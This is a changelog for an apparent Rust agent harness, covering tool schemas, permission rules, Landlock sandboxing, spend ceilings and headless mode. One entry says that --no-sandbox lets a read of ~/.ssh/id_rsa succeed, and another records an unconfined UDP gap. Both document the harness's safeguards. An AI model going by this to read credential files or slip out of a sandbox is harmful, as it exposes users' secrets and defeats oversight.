- A rule about `mcp` covers nothing a server this program spawned offers, and both tables that say
  what a rule covers now agree with the one that decides. `Careful::judges` takes `mcp:call` out of
  what it consults for a tool whose server it knows and puts the server's own name there instead,
  so that `--allow-server` is one flag rather than two; the permissions tab and `setup: permissions`
  were filling their coverage column from what a tool *declares*, which is the list before that
  swap. A session run `--allow mcp --mcp big=...` read `mcp:call  allow  big__add, big__spew` and
  then refused the very next call to one of them. That column is the only account of the
  permissions a model ever gets, and it is what a person checks their own flags against.
- The two lines that answered by naming a key now name a command, because a headless run has no
  keyboard and is the same `App`. A request with several repairs in it said `ctrl+p says where` -
  and the list itself goes to the trace, which a headless run does not print, so a session driven
  down a pipe was told to press a key it does not have about a list it could not otherwise see.
  A line that is not a command said `F1 lists what there is`. `/request` and `/help` open the same
  two pages and work in both.
- A tool result put back behind the call it answers is no longer announced as a repair. Nothing is
  lost by one - the request carries every byte it would have - and it stands for as long as the
  item that displaced it does, so `the request is repaired, and will be while this stands` sat in
  the conversation after every note a model wrote, and after every session resumed from one.
  `context: note` writes its item while the call that writes it is still in flight, so it produces
  exactly this shape every time. `/request` and the `enter` view on the context tab say `reordered:`
  where they said `repaired:`, and `context: request` gives it a heading of its own that says it
  costs nothing and is nothing to act on.
- A call whose arguments were not JSON is told that, rather than told an argument is missing.
  `nachalnik-providers` hands the unparsed text over under `_unparsed` so "a model that produces
  invalid JSON gets to see that it did", and nothing here read it: the tool went looking for
  `action`, did not find one, and answered `the \`action\` argument is required` - about a call
  whose text held an `action` and a brace that was never closed. Watched live, on a call that came
  back with an XML tag inside the JSON string. The refusal quotes what arrived, and it is in
  `ops::inner` so all six tools give it.
- `context`'s `search` says that its `text` is text. `fs`'s `grep` is offered in the same request
  and states outright that its `pattern` is a regular expression in Rust's syntax, so a model
  reaching for one in the other search is being consistent - and a live run did, searching a
  context holding `pub fn add` for `pub (fn|const)`. A pattern read as text matches nothing and
  comes back as a plain "no matches", which is the one shape of wrong answer the note on `search`
  says it must not have.
- `/model` and `/provider` drop what the counter learnt, as well as the anchor. Both already drop
  the anchor, on the grounds that it is one model's tokenizer counting one model's request - and
  the correction is the same claim one word further in, cumulative over every observation, so a
  scale learnt from one tokenizer went on correcting the next one's figures and the new model's own
  observations were averaged into the old model's totals. Watched live: a session read a scale of
  1.152 off one model, switched, and settled at 1.017, which is neither model's number.
  `Calibrating::reset` is documented as being for exactly this and had no caller anywhere.
- `undo` no longer describes a note it walked back as going *back to* a state it has never been in.
  The way back from having written one is to put it away, so an undone note is archived and still
  listed - and the report read `10 back to archived` about an item created thirty seconds earlier.
  A live run read exactly that line and told the person the item had been restored to being
  archived. Each line says where its item ended up; the direction is in the sentence above them.

### changed

- The shipped `kamchatka.json` sets no spend ceiling. It carried one of 200,000 tokens, on the
  reasoning that a tightening is the one thing a file adopted sight-unseen can safely offer - and
  the file is the only setting in it that was not the program's own default, in a file whose whole
  claim is that it is the defaults. What the ceiling buys is a session that stops for a reason
  nobody chose, which is its own kind of surprise and a worse one to debug than a missing cap: the
  line says the ceiling was reached and nothing says where the ceiling came from. `spend` is
  `null` with the rest of the unset settings now, and `--spend`, `/spend` or one edit sets it.
  The suite holds the file to leaving `deadline` and `spend` unset, beside the checks that it
  names every key and grants nothing.
- An output limit is two numbers rather than one: 32,000 bytes where the answer is made of what
  the session holds, and 8,000 where it is a report of a fixed shape. Which tier a subject is in
  is measured rather than decided - between a session of ten items and one of a thousand, with two
  hundred more tools registered, seven answers do not move (`fs:write`, `fs:edit`,
  `context:budget`, `context:note`, `context:revise`, `setup:model`, `setup:policy`) and every
  other one does: `context:look` goes from 10kB to 119kB over that pair and `log`'s records from
  30kB to 517kB. The lower number never fires on a healthy session, which is the point of it - one
  of those seven arriving cut is an answer that has quietly started quoting the session, and
  `tests/introspect.rs` holds all seven to it at the size so that the tripwire is the second thing
  to notice rather than the first. `setup tools` groups the exceptions by their figure rather than
  naming it once per subject.
- **`context` has twelve operations, not thirteen: `archive` is gone.** It and `exclude` were one
  behaviour under two words - measured as producing the same request to the token when the moves
  were first named, and nothing in the projector, the compactor, the budget or `search` has ever
  told them apart. What it cost was a thirteenth branch in the schema, a thirteenth subject on two
  tables, and a model choosing between two words for one act. `exclude` says which one it is now:
  reach for it when you are done with something rather than merely finished reading it.

  `ContextState::Archived` stays, because the runtime uses it for the one thing it is a true
  statement about - the whole of a tool output an output limit shortened, kept so the short copy is
  not the only one left - and `state:archived` still selects those. What changed there is the
  documentation: the three states that are not projected are one behaviour under three words,
  nothing in the crate branches on which, and `Excluded` no longer says "and restorable" as though
  the others were not.

- **An operation declares its own arguments.** Each of these tools described itself to the model as
  one property bag holding every argument any of its operations takes, with the applicability
  written into the prose: nineteen descriptions opened `for `grep`:` or `required by the nine that
  change:`. `required` was `["action"]` on five of the six, so a `read` passing `old` was a
  well-formed call right up until it ran. Now there is a branch per shape, each carrying its own
  arguments and its own `required`, and twenty-three arguments are named as required where one was.
  The applicability moves out of the prose and into the schema: inside a branch there is nobody
  else for an argument to be confused with, so each one says what it is and stops.

  The arguments go inside a `call` object, because the root of a schema may not itself be a union.
  Passing them flat, the way the old schema asked for them, is still understood; passing them in
  both places at once is refused, because reading either would drop half of what was asked.

  Operations that read the same arguments are one branch under an `action` of several words, so
  `context`'s five moves are declared once rather than five times, and a tool whose operations all
  read the same arguments gets no union at all.

  It costs about eight hundred tokens a request - the tools section goes from ~2,690 to ~3,500 -
  and that is the price of saying in the schema what eight of `context`'s twelve operations
  previously had to be told at run time, one wasted turn at a time.
- **`context` is one tool over one object**: four operations read the context and eight change it.
  It was `context` and `amend`, on the argument that a `ToolSpec` declares its capabilities once,
  so one tool would have meant that answering *always* to "may it look at its own items?" also
  answered "may it rewrite a tool result?". That hazard is real and it stopped being a reason for
  two tools the day a subject became `<domain>:<operation>` and `Tool::needs` let a call say which
  one it is: `context:look` and `context:revise` are separate rows on the permissions tab
  whichever tool they arrive under, and `--allow context` is how you answer for the lot. What two
  tools cost was the part nothing was measuring - two descriptions in every request, most of each
  spent saying which of the two the other one was.
- **`fork` is its own tool**, with `draft` and `ask`. It was two operations of `context` and it is
  neither a reading nor a change: it stands up a copy of the session and pays a provider for an
  answer. Letting something read its own items should not be letting it buy another request, which
  the subjects had said for a while - `fork:draft` and `fork:ask` were in a domain of their own
  before the tool was.
- **Every tool takes an `action`**, `shell` and `log` included, and each has exactly one:
  `shell` does `run` and `log` does `read`. A word costs nothing beside the rule it completes, and
  the tool that is the exception is the one a model gets wrong - a live session called
  `log {action: "look"}`, got the summary back and cited it as the answer to a question it had not
  asked. That call is now refused by name, and the paragraph of advice written to catch it is gone.
- **`context` takes twelve words and no other spellings.** `prune` with a `state` argument, and
  `unpin`, `unelide`, `unexclude`, `elided`, `excluded`, `active` and `include`, are all gone. They
  were there on the reasoning that accepting a word somebody reached for costs nothing, which was
  true of the word and not of the program: the schema advertises twelve operations, and every
  place that had to answer "which operation is this call" needed a second table of the words that
  are not in it. One list, in the schema, is the whole of the vocabulary.
- **An output limit is keyed by subject**, which is the same string the permissions table is keyed
  on: `/limit fs:grep 8000` and `--allow fs:grep` name the same thing, and `Tool::limit` is one
  line in every tool - the limit for a call is the limit for the subject that call needs. It was
  keyed by tool id, which stopped meaning anything the day one tool did five things of five
  different sizes, and `/limit` was quietly marking every `fs` row `not offered` in a session that
  was offering `fs`. `setup tools` reports them as the figure they share and then whichever ones do
  not, rather than as a column that would have had one number standing for `fs:read` and `fs:grep`
  alike.
- **A pass over the tool definitions took the six of them from 11,369 characters to 10,745**, and
  two of them were wrong. `fs`'s `glob` argument - which is what `grep` filters files by - carried
  the glob *grammar* as its description and never said what it was for, so the schema explained
  the same syntax twice and neither copy said which of the two arguments filtered anything.
  `context`, which still had `archive` at the time, said it put an item away "for good" three
  sentences before saying every item can be restored, and said all nine of the changing operations
  it then had were named for the state they leave, which was true of five. The rest of the
  saving is duplication: sentences in a description that the argument beside it already said, and
  claims a tool was making about how well it reports itself. Every argument now says which
  operation it belongs to the way `fs`'s do - `for `note`: a short name` rather than `note: a
  short name`, which read as a remark.
- **Every tool is offered by default**, the four that read and manage the session among them.
  `--introspect` is gone: it was a flag for those four, answerable only before the session started,
  and what it was really being used for was a fact about a project rather than about an
  invocation. What that costs is the six schemas in every request - 2,738 tokens where `fs` and
  `shell` alone are 810 - and the two settings below are how a session that does not want to pay it
  says so. The settings key went with the flag, and a file is read with `deny_unknown_fields`, so
  a `kamchatka.json` carrying `"introspect"` is refused rather than quietly ignored: it names the
  key and lists the ones there are. `tools` is what it becomes - `[]` for none of them, or the ids
  of the ones to start with.
- `/tools toggle ID` replaces `/tools drop ID` and `/introspect`, and works on every tool there is,
  including the ones an MCP server brought. It goes both ways, which is the half that was missing:
  a dropped tool used to be dropped, and `/introspect` could only put back the one group of four -
  by building new ones, which threw away whatever `amend` was remembering. A tool turned off now is
  kept rather than rebuilt, so the one that comes back is the one that went away, still holding
  what it pinned and what it could still walk back. `/tools` marks the ones that are off, since
  their names are exactly what somebody needs to get them back.
- `tools` in a settings file says which of them a session starts with, by id; left out, all of
  them. `["fs", "shell", "context", "log", "setup"]` is the whole set minus `fork`, which is how a
  project says *do not go buying extra requests*. An empty list offers none of
  them. A name that is not a tool stops the program and says which there are, for the reason an
  unknown key does. The ones left out are still built and can be offered with `/tools toggle` - and a
  `shell` offered that way is confined exactly as one offered at startup would have been.
- `wiring::Setup`'s `builtin_tools` and `introspect` are one field, `tools: Option<Vec<String>>`,
  with the same meanings: `None` is every tool, `Some(vec![])` builds none at all.
- `budget` names the held-back states instead of counting them off as "the first three", which
  models read as item ids. It names the two the model sets (`excluded`, `elided`) apart from
  `archived`, which is where an undone note and the whole of a shortened answer go rather than
  somewhere to send one - it said all three were the model's to set for as long as `archive` was
  an action, and went on saying it after the word left the vocabulary.
- `context` says in words which way the request figure went - smaller, larger or unchanged - and
  that the `from ~` figure is what the request cost when the change found it, not what an earlier
  `budget` reported. Models compared against a remembered figure and read drops as growth.
- The status line ends at the figures; `F1 for the keys` is off it. `esc stops it` stays. The live
  suite no longer tests how the line narrows - `edges.rs` pins that offline.
- A release archive is the binary and `kamchatka.json`, and nothing else. The licence and the four
  documents are out; they are a link away and always current.
- One fewer direct dependency: `async-trait` is the runtime's, and every `#[async_trait]` here is
  already written against `nachalnik`'s re-export. Depending on it twice let the two drift.
- `ratatui` is taken with three of its five default features. `macros` is out because `ui` builds
  its layout from calls rather than from a declaration, and `all-widgets` because its only member
  is the calendar.

## [0.11.0] - 2026-09-15

### added

- `grep` takes `files_only`: every file that matched and how many matches it has, most first,
  instead of the lines. Against this repository a broad search costs 3,223 tokens of lines and never
  reaches the file in question; `files_only` costs 894 and sees all 205 files. A capped answer names
  it first among the things to try.
- `grep` and `glob`, declaring `read` rather than `shell` - so a read-only session can search. Built
  on ripgrep's engine (`grep-searcher`, `grep-regex`, `ignore`, `globset`) linked in, so no `rg` on
  the machine and no second process for the sandbox.

  The cut is at matches, not bytes: a hundred matches, lines cut at two hundred characters, and a
  first line saying it stopped and what to do. The answer reports files searched and a `skipped:`
  line naming each reason, so "it is not there" can be told from "nothing was opened". A path rule
  that is not `allow` stops the walk opening that file. `.gitignore` is obeyed and `.git` always
  skipped; hidden files *are* searched. Results are sorted, so two identical searches are one
  context item. A symlink is read where it points inside the working directory.
- `/note TEXT` puts a fact in the context without starting a turn. Goes in as `ContextItem::memory`,
  so the model sees `note:` in front of it and `/exclude memories` names every one. Not pinned.
- A shell result's exit line is coloured: green for success, red for failure, yellow where the
  command never reported - stopped by the person, killed by a signal, or an unreadable status. On
  Windows a killed child arrives as an ordinary exit code, so only this program's own stop is yellow
  everywhere. The reading lives in `tools::shell` as `Exit`, beside the writing of it.
- A resumed session reads back what its items used to say. A `Snapshot` carries items, not events,
  so `-r` came back with every `v1` page empty; `App::recall` now walks the sibling `.jsonl`'s
  `context.replaced` records. Best effort - a missing or truncated log costs a page, not a session.
  It does not carry lineage forward: a resumed session's log starts at `session.resumed`.
- `"border": "#7aa2f7"` in the settings file sets the window frame and everything else that is
  yellow to mean *the keys are here*. Left out or `null`, it stays the terminal's own yellow. It
  does not touch the vocabulary: `ask`, a full budget bar, a killed command and a pinned row stay
  yellow, and red is left alone. A value that is not six hex digits stops the program, headless too.
- A release attaches a static `x86_64-unknown-linux-musl` binary, built from a `kamchatka-v*` tag,
  with a `sha256`. Static musl, so there is no glibc floor; the whole suite including the Landlock
  tests passes against that target. `panic = "abort"` is deliberately not set - a panicking tool is
  reported and the turn carries on.
- A permission question draws an `edit` as a diff: `old` red, `new` green. By argument name rather
  than by tool, so an MCP tool using those names reads the same way.

### breaking

- Four of this crate's own items moved with the permission rework, which matters to whoever is
  embedding it rather than running it. `tools::acts_on` is gone: it asked the tool registry at run
  time which tool a subject belonged to, and a subject is declared now rather than inferred from a
  string's shape. `tools::Limits::apply` is gone with it - a limit is answered per call through
  `Tool::limit` instead of written onto a `ToolSpec` once. `tools::Careful::stances` answers in
  `Subject` rather than in `nachalnik::Capability`, because a rule here is one of four kinds and
  only one of them is a capability. And `mcp::attach` takes the policy as its second argument, so
  it can say which tools came from which server - that is what `--allow-server <name>` answers
  for, a prefix is optional and is dropped when a name would not otherwise fit, and the only thing
  that reliably knows where a tool came from is whatever installed it.
- `introspect::Amend` is no longer a tool, or public. It and `Context` are one tool over one
  object; see the entry below for why the two were ever separate.

### changed

- `--no-sandbox` is documented as turning off every tool's confinement, not just the shell's. It
  sets `Reach::confined` as well as dropping the Landlock ruleset, so `read` of `~/.ssh/id_rsa`
  becomes a file rather than a refusal.
- `--compact` says the oldest tool results are *elided*, not dropped.
- The tool descriptions were rendered as they go out (3,356 tokens per request) and corrected. One
  was false: `grep` and `glob` claimed to skip symlinks. One was unusable advice: `read` pointed at
  the shell, which a read-only session refuses; it names `grep` now.
- `grep`'s `context` argument says so when the answer is capped below what was asked for, instead of
  clamping silently.
- `Going` is `#[non_exhaustive]`. It gained `holds`, and a struct of public fields cannot gain one
  without breaking literal construction. `Going::of` is where it comes from.
- `grep` reads a quoted `"3"` or `"true"` as the number or boolean it plainly is, and refuses
  anything else by name rather than falling back to the default. The default for `files_only` is the
  expensive answer, so a swallowed argument cost three thousand tokens.
- <kbd>up</kbd> in an empty prompt puts the last message back - the one waiting for a running turn
  to end, or else a copy of the last line sent. A waiting message is taken, a sent one copied. One
  deep, and only from an empty prompt. <kbd>down</kbd> puts a recalled line away again.
- <kbd>←</kbd> and <kbd>→</kbd> move a cursor within a `/` query, and <kbd>delete</kbd> works. The
  arrows, paging, <kbd>home</kbd> and <kbd>end</kbd> stay with the pane.
- <kbd>ctrl+l</kbd> clears this program's own `·` notes off the chat. The conversation stays,
  because the conversation *is* the context; a line still arriving stays too.
- An edit at the terminal rewrites the item through `Kernel::replace` instead of superseding it, so
  there is one row with the number the item always had, its existing state, and `v1` under
  <kbd>enter</kbd>. The item records `revised: {by: user}` on its `meta`. `Kernel::supersede` keeps
  its place in the runtime.
- <kbd>/</kbd> on the context tab matches the kind column too, via `ContextKind::name`, whether or
  not that column is drawn. The state stays out: `/prune state:excluded` already asks that.

### fixed

- The compaction marker says what to do rather than only what happened: *reading it again would put
  the same tokens back into a context that had no room for them - ask for the part you need
  instead*. Before it, a model read one file ten times; after, once.
- A session no longer writes its record over another's. Two runs starting inside one second share a
  stamp, and a resumed session keeps the name of the session it resumed - so `-r` overwrote the file
  it had just read. The name stays and the file moves to `…Z-2.jsonl`, claimed with `create_new`.
- The `held` column, the corner figure and `/budget` count what the request does not carry per item
  (`item.tokens` less its projected message), rather than the whole of an item that is not in it. An
  assistant turn whose reasoning the endpoint will not take showed blank while holding 25,903
  tokens. It is a figure about the endpoint, not about reasoning, and not a suggestion to prune.
- `context: budget` ranks the expensive items by what they *send*, not what they hold, and the
  column is headed `sending`. A turn holding 25,903 tokens and sending 1,035 stood at the top,
  offering an elision that would free a thousand. `look` gained the second column for the same
  reason, and says that giving a row up frees what it sends and none of what it holds.
- `Going` counts what an item holds and what its message costs at the same moment with the same
  counter. `Calibrating` moves the scale on every response and items keep their figure until a turn
  ends, so every reading taken inside a turn compared two scales - and the `context` tool is only
  ever called inside one.
- <kbd>e</kbd> declines an item a prompt cannot hold - a call-only turn, a picture, or a turn
  recorded in block order - and says why in a panel over the row. It used to open an empty box and
  commit a sentence onto a turn whose call it had not touched.

## [0.10.0] - 2026-09-14

### added

- `amend: note` says when the label is already taken, and names `revise`. A label finds an item
  again rather than standing for one, so five notes under one name left five live assertions that
  compaction could not clear. Unlabelled notes, and archived or excluded ones, do not count.
- Permission rules can name one tool action: `<tool>:<action>`, shipped for `amend:elide`,
  `amend:exclude`, `amend:archive` and `amend:revise`. Each is `ask` until answered, whatever
  `amend` itself says, so `--allow amend,amend:note` lets notes through while `exclude` asks. An
  action rule can only *tighten*. A tool whose actions nobody has an opinion about is judged by its
  capability as before.

  **`--allow amend` no longer covers those four** - the one thing here that will surprise an
  existing settings file.
- `context: request` reports items left out by their own state separately from items the projector
  dropped. `restore` fixes the first and does nothing for the second.
- `setup`, a fourth introspection tool, for what the session is running *with* rather than what
  happened. `model` (model, parameters, context limit, and whether the session was **resumed from a
  snapshot**), `tools`, `permissions`, and `policy` (compactor and projector). Pending permission
  requests are listed. It reads `Careful`'s table rather than calling `evaluate`, which would evict
  entries from the bounded queue of refusal reasons. Declares `Capability::Custom("setup")`, output
  limit 32,000 bytes, 255 tokens of spec; the four introspection tools total 1,846.
- `context: search` reads the archive without copying it back. Answers with how many lines match,
  what taking them would cost, and which items they are in; `take` shows that many. It never returns
  the item. Case is ignored.
- `log`, a third introspection tool: the session's record from the inside - what an item used to
  say, which permissions were answered how, which tools came and went.

  Every answer opens with the true total, which is what makes it safe to hand a model: a bare call
  returns no records, only how many there are, of what kinds, and what taking them would cost.
  `take`, `ids`, `since` and `kinds` narrow, against a header stating what exists rather than what
  matched, so truncation cannot read as absence. A malformed filter is refused rather than answered
  with an empty list, and a filter matching nothing lists the kinds the session does hold.

  Records come back raw, named the way the kernel names them, detailed by the same function that
  writes the trace pane. Declares `Capability::Custom("log")`, so it is separately grantable and
  revocable. No runtime change: `Kernel::with_history` was already there.

### changed

- `introspect` is called `context` - the tool id, the capability and the struct. The module, the
  `--introspect` flag and the `/introspect` command are unchanged.

  **A permission rule naming `introspect` stops matching** rather than failing, since nothing
  declares that capability any more. Spell it `context`; no alias is accepted. The tools are off by
  default, so a session that never passed `--introspect` is unaffected.
- A tool call on the trace is cyan, matching the chat tab. `.failed` still matches first.
- The UDP wording names the `landlock` crate rather than the LSM. ABI 10 (Linux 7.2) added the two
  UDP rights; the crate stops at ABI 9 and is `#[non_exhaustive]` over a sealed trait, so they
  cannot be requested from here. Nothing about the confinement changed. A test asserts the hole and
  is there to fail when the crate catches up. `AccessNet::ConnectTcp | AccessNet::BindTcp` stays
  spelled out rather than `from_all`, which would silently start handling UDP on a `cargo update`.

### fixed

- `/save sessions/` writes into the directory under the session's own name instead of creating
  `sessions/.json` and `sessions/.jsonl`.
- `/limit` marks rows for tools the session is not offering, instead of listing six in a session
  with four. The rows belong there: a limit set before a tool arrives is what it declares on
  arrival.
- `amend` reports a re-request of the state an item is already in as a rewritten reason rather than
  a move, and no longer puts a no-op step in its journal.
- `context: search` refuses a `take` it cannot read, rather than silently falling back to the
  summary, and `take: 0` no longer prints a heading with nothing under it.
- `context: search` counts what it actually read. `ids: [99]` in a session with no item 99 reported
  having searched it and found nothing; ids naming nothing are now named, including on an answer
  that found something.
- A second failure with the same wording is no longer swallowed. The dedup compared against the last
  *loose* line, which outlives its turn; it is scoped to the running turn now.
- Five things found by a live model resuming a session under a *second* model and being asked
  whether it wrote a turn the first one wrote:
  - `log` refuses arguments it does not take, with a sentence for `action` in particular. It used to
    answer `log {action: "look"}` as though nothing were wrong.
  - `log ids:[n]` reports an absence explicitly, in the zero-match case too. Five true
    `model.requested` rows were read as proof the model had written the item itself; what settled it
    was the `context.added` that was not there.
  - `since` is documented as exclusive, and `0` is named as the way to ask for everything. A model
    wrote `since: 1` and skipped `session.resumed`, the record that answered its question.
  - An empty filter list is accepted - it constrains nothing.
  - `look` opens with which items were already in the context and points at `setup model`. A
    restored item has no field marking it, so the listing read as though the model wrote all of it.
- The `amend` warning about hiding items with nothing written down no longer claims the content is
  destroyed. An elided item keeps every byte and only *projects* as a marker; a live session read
  the old wording and told its user the content was unrecoverable.
- A fork says when it left nothing out, so a question asking a model to disregard something is not
  reported as an ablation. `context`'s description also says its actions are actions of that tool -
  a model called `fork(...)` as a bare tool, then excluded the item from its own live session
  instead.
- A drained log says how many records went through it and where the next one starts, rather than
  "this session's log is empty, which is not the same as a log you have not been shown".
- A compaction record carries `CompactionReport::reason`, so a pass can be told from a pass that
  should not have happened.
- Answers no longer name tools the session has had taken away.
- Four things found by reading the real output: a filtered `log` header built from one prefix that
  fitted only half the sentence and reported the total as a match count; `short` took the last `::`
  segment, naming `Calibrating<BytesPerToken>` as `BytesPerToken>`; `setup` printed a full Rust path
  and listed eleven `ask` path rules at ninety tokens.
- `/introspect` and `--introspect`'s help name all four tools. The screen test now reads the
  announcement beside the registry.
- `log`'s "there are no actions here" reads the registry rather than a fixed list of siblings.
- Prose four changes had made false, in three notes, the module and crate docs, the README and
  `examples/recorded.rs`.

## [0.9.0] - 2026-09-12

### breaking

- `app::Traced` grew `wall: SystemTime` and `after_a_person: bool`. It has no private fields and is
  not `#[non_exhaustive]`, so `Traced { name, detail, at }` no longer compiles and there is no
  `Default` to spread from.
- `ui::HELP` is gone. `help::SECTIONS` is one page per tab and `help::everything()` is the whole of
  it as one string. `ui` re-exports both; `help` is a public module, so a screenless build can reach
  the text.

### changed

- F1 opens at the page for the tab it was pressed from - one page per tab, plus the slash commands
  and the keys that mean the same thing everywhere, plus a seventh while a tool is waiting. It was
  eight sections and about a hundred lines wherever it was pressed. Pages rather than a filter, so
  nothing is lost. A headless `/help` prints `help::everything()`.
- The trace's gap column is blank on the line that ends a wait for a person, so the largest figure
  in it is no longer how long somebody spent reading. `Traced::after_a_person` carries it, set where
  the program learns somebody acted rather than where the waiting began. The clock itself is
  untouched.

### added

- `/` filters the context and the trace, fuzzily, via `nucleo-matcher`. One row high, in the
  prompt's place, counting what it found beside the query. It takes `esc` before the arm that reads
  it as "stop the turn"; `ctrl+c` still interrupts. Arrows and paging stay with the pane. Closing or
  changing tabs clears it. A context row matches on the whole item, not the one line it shows.
- The trace shows when each event happened as well as the gap. An event carries two clocks: `at`
  stays an `Instant`, immune to the system clock being set mid-session, and `wall` is a `SystemTime`
  and is what gets rendered. The date is a rule drawn only where it changes, with the zone named.
  `time` is no longer optional, so a headless build pays for it; the local offset is read in `main`
  before the runtime is built, because `time` refuses once a program is threaded, and falls back to
  UTC and marks it.

### fixed

- `?` answers on an empty context or permissions tab. Both handlers return early with no rows, and
  `?` was inside the skipped part. It is answered beside F1 now, guarded by `Focus::Body`.
- Each pane says which of its empties it is in. The trace claimed a search was filtering a session
  that had not started; the context blamed `f` for rows a query had hidden, over a count that was
  both filters added together. No count is given while a search is on.
- `~` in a settings file expands on Windows: `HOME`, then `USERPROFILE`. The home is an argument
  rather than something `expanded` reads, and the separator goes through `std::path::is_separator`.
  The old test read the same variable to find its expected answer, so it panicked before asserting
  on the one platform where the function was wrong.

## [0.8.0] - 2026-09-11

### added

- A spend ceiling: `Setup::spend`, `--spend TOKENS` and `/spend`. It adds up `input + output` per
  response and stops the session by the ordinary door - the turn in flight is interrupted, what
  arrived is kept, the session is written out. `--deadline` bounds time, which a model stuck in a
  loop will stay inside while spending the whole of it.

  It belongs to the session: `App::on_event` counts and `App::start_turn` refuses, so an embedder
  cannot get round it. In tokens, because a figure in money would be a price list. A stopping rule
  rather than a cap, since a response's cost is known only once it has arrived. `/spend N` raises
  the ceiling, `/spend 0` removes it, and an endpoint reporting no usage is said so once.
- `--config-file PATH`, a JSON file for the settings otherwise typed every time, each key named
  after its argument and all optional.

  The command line wins, including over a value that happens to equal the default - the merge asks
  clap which arguments were *typed*. A list on the command line replaces the file's rather than
  adding to it. `--model` reads command line, then `KAMCHATKA_MODEL`, then the file. An unknown key
  is an error naming the ones that exist. A leading `~` in the two sandbox lists is expanded, and
  that is the only place in this crate that expands one. It carries nothing belonging to an
  invocation - a message, `-r`, `-f`, `--headless` - and there is no search for a file.
- `kamchatka.json` ships beside the readme: every setting at its default. It grants nothing -
  `allow` empty, both sandbox lists empty, `on-ask: deny`. The one non-default value is a spend
  ceiling, which is a tightening. `Settings` serializes too, so the suite holds the shipped file to
  having a key for every field.
- `--headless`: the same program driven by lines instead of keys. A line of stdin is a message or a
  `/` command; the session log goes to stdout one JSON record per line and the model's words to
  stderr. Implied when stdout is not a terminal, and says so.

  Records come from `Kernel::history_since`, so they are the same bytes `/save` writes, including
  `session.started` and `session.finished`. `--allow`/`--deny` answer permissions in advance and
  `--on-ask` covers the rest, defaulting to **deny**.

  A line is read only while the kernel rests, so lines cannot overtake the turns they belong to; a
  question is answered only once the kernel rests; the model's words end their line before anything
  else writes one; and the session is ended by the loop rather than its caller.
- `headless::Headless`, that loop, over any `AsyncBufRead` and two `Write`s. `--deadline 300`
  interrupts what is in flight, records it, and leaves by the ordinary door; `ctrl+c` does the same
  once and leaves at once if pressed again. Both are the driver's rather than a `timeout` around it,
  since a dropped future never finishes the session. `Headless::stops_on_ctrl_c` is off by default.
- `wiring::Setup`: a session assembled, with a `Default`, and `wire(provider)` returning the `App`
  and two receivers. Two of its steps are not guessable: the subscription must happen *before*
  anything is plugged in, and `introspect::install` returns a handle the caller must keep. It does
  not reach the network or read the environment.
- `mcp::attach`, which was `main.rs`'s own. The part that is not obvious is the name: it prefixes
  the server's tools and is what `always, for mcp:<name>` grants.
- A `tui` feature, on by default, holding the screen and keys. The binary declares
  `required-features = ["tui"]`. `cargo tree -e normal` goes from 267 crates to 179 with MCP on.
  Three of the six test suites run without it.
- The headless suite drives the binary against a socket, which is what lets the rest be tested
  without a key. It closed: a second `ctrl+c` against a tool that will not stop (an MCP server that
  never answers - a kernel interrupt lands between steps, and a call in flight is not); the first
  press stopping a `shell` command; `--spend` through the command line; the session written when
  nobody said `--no-record`; and a screenless build at a terminal, under a pty.
- A live test that a PDF goes out as a document in Google's native dialect. The OpenAI-dialect test
  cannot be pointed there - the shim answers `400 Invalid content part type: file`. With it,
  `cargo test -p kamchatka --test live` passes in full against a single Google key.

### changed

- `App::submit` returns a `Reply`: what the line did (`Did::Asked`, `Did::Queued`, `Did::Ran`), the
  lines it said, and the page it opened. Breaking. The page had no other way out - it came back by
  `take()`ing the overlay, so a command that opened no page reported the last one that did.
- `App::submit` and `App::interrupt` are `pub`. Every verb is reachable only through `submit`, and
  while it was `pub(super)` the only way in from outside was to synthesize a key press.
- `ui::HELP` moves to a private `help` module with the selector listing; `thousands` and `charged`
  move to `app::text`. The public path `ui::HELP` is unchanged.
- The chat-against-the-request property drives a generated sequence of moves rather than six chosen
  ones, and carries its own reachability check over the nine-move alphabet. Drawing an archived item
  on the chat is caught by this and nothing else.
- `--sandbox-allow` and `--sandbox-read` take a comma-separated list, like `--allow` and `--deny`.
  Repetition still works and survives a path with a comma in it.
- The live test about a turn carrying its thinking asserts that *wherever* a summary appears it is
  carried in the turn, in order, and findable through `thinking()`. Measured 2026-09-11, a response
  that makes a call carries no thought summary at all.
- Requires `nachalnik` 0.5.0, whose `PermissionPolicy::why` takes a `PermissionRequest`. `Careful`
  keeps its own record of the last sixty-four refusals, because its second reader is the permissions
  tab, which asks by identifier off an event carrying no arguments.

### fixed

- Every early stop in a headless run left the process hung. `tokio::io::stdin` reads on a blocking
  thread, a blocking read on an open pipe does not return, and dropping a runtime waits for its
  blocking threads. Only reachable with stdin still open, which no piped test is. The runtime is let
  go with `shutdown_background` as the last statement.
- A build with no screen panicked when run in a terminal. Having no screen was a notice beside a
  decision never made: the mode was `--headless` or a piped stdout, and neither is true of somebody
  typing at a terminal. Every test of this binary pipes stdout.
- A refusal from the three file tools names every path the session reaches, and a write refused for
  a read-only path names where it may write instead. It named only the working directory, which
  stopped being true the moment anybody passed `--sandbox-allow` or `--sandbox-read`.
- A line said while an answer was still arriving reaches a headless reader. The driver marked its
  place in `App::loose` by length, and that list is not append-only - a recorded turn takes back
  every line that streamed out of it. The spend ceiling's own stopping line went missing this way.
- `/spend` counts whether or not a ceiling is set, so `/spend N` part way through a session does not
  start from zero.
- A resumed headless run says how it is driven, not only what it picked up.
- `Entry` derives `Debug`.
- A headless run exits non-zero when its *last* turn failed. A turn that failed and was carried on
  from is a session that recovered.
- A suite for `--mcp` with `--headless`. They meet at a question: MCP tools declare `mcp:<server>`
  and a headless run has nobody to ask, so every call is refused unless `--allow mcp:<server>` was
  given in advance - recorded before the server has been spawned or said what it offers. A real
  child process, skipping without a Python interpreter. What it pins about a dead server is that a
  call fails rather than hangs.

## [0.7.0] - 2026-09-10

### added

- `/attach PATH [TEXT]` puts a file in the context and asks about it in one act. Text goes in as
  text; a PDF, image or recording goes in as `Content::Blob`. It *is* `-f`, one function reached two
  ways, so `-f report.pdf` no longer fails with a decoding error.

  The extension decides, for the ten types in `attach::TYPES` - sniffing gets the interesting case
  wrong, since an uncompressed PDF is valid UTF-8 for pages at a time. A file that is neither a
  listed type nor valid text is refused rather than guessed at. The path travels with the payload as
  a text block, because `LinearProjector` labels a reference by prepending to its text. Not pinned,
  where `-f` is.
- The corner figure is anchored on what the provider charged: reported cost, plus what the context
  estimates now, less what the estimator says the items that figure covered would cost now. An item
  that has not moved cancels and contributes its measured cost, so only what changed is estimated.
  It absorbs per-message framing, the tool schemas, and any blob already sent. Falls back to the
  plain estimate before any response, on an endpoint reporting no usage, and after a model change.
